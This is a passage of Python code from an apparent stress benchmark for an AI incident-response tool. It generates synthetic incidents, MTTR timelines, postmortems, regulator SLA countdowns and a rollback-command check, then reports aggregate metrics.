            affected_user_pct=float((idx * 13) % 100),
            error_rate_pct=float((idx * 7) % 60),
            p99_latency_ms=float(300 + ((idx * 410) % 6000)),
            data_exposure=(fm == FailureMode.PII_LEAK),
            regulatory_scope=regs,
            safety_policy_breach=(fm in (FailureMode.PROMPT_INJECTION, FailureMode.TOOL_MISUSE)),
            previous_stable_model_id=f"llm-router-v{1 + (idx % 5)}.0",
            detected_at=detected_iso,
        )
        packet = generate_incident_packet(signal)
        severity_counts[packet.assessment.severity.value] += 1

        tracker = MTTRTimelineTracker(
            incident_id=signal.incident_id,
            assessment=packet.assessment,
            detected_at=detected_iso,
        )
        ack_offset = 2 + (idx % 10)
        contain_offset = ack_offset + 5 + (idx % 15)
        mitigate_offset = contain_offset + 8 + (idx % 25)
        tracker.record(TimelinePhase.ACKNOWLEDGED, _format_iso_utc(detected_dt + timedelta(minutes=ack_offset)), "oncall-ml")
        tracker.record(TimelinePhase.CONTAINED, _format_iso_utc(detected_dt + timedelta(minutes=contain_offset)), "oncall-ml")
        tracker.record(TimelinePhase.MITIGATED, _format_iso_utc(detected_dt + timedelta(minutes=mitigate_offset)), "incident-cmd")
        mttr_records.append(tracker.compute_metrics())

        pm = generate_five_whys(signal, assessment=packet.assessment)
        postmortem_count += 1

        eval_iso = _format_iso_utc(detected_dt + timedelta(hours=30))
        slas = compute_regulator_countdowns(signal, as_of=eval_iso, assessment=packet.assessment)
        regulator_slas_evaluated += len(slas)
        for sla in slas:
            if sla.status == RegulatorStatus.OVERDUE:
                overdue_slas += 1
            elif sla.status == RegulatorStatus.URGENT:
                urgent_slas += 1

        digest_hasher.update(f"{packet.packet_id}:{pm.root_cause[:16]}:{len(slas)}".encode("utf-8"))

    cmd_plan = verify_rollback_plan(sample_commands, environment="production")
    elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 3)
    total_ops = iterations * 4 + len(sample_commands)
    throughput = round(total_ops / max(elapsed_ms / 1000.0, 1e-6), 1)

    return {
        "benchmark": "incident_runbook_gen_stress",
        "iterations": iterations,
        "incidents_processed": iterations,
        "postmortems_generated": postmortem_count,
        "regulator_slas_evaluated": regulator_slas_evaluated,
        "overdue_slas": overdue_slas,
        "urgent_slas": urgent_slas,
        "commands_verified": cmd_plan["total_commands"],
        "blocked_commands": cmd_plan["blocked_count"],
        "caution_commands": cmd_plan["caution_count"],
        "severity_distribution": severity_counts,
        "mttr_summary": aggregate_mttr(mttr_records),
        "elapsed_ms": elapsed_ms,
        "throughput_ops_per_sec": throughput,
        "deterministic_digest": digest_hasher.hexdigest()[:16],
    }
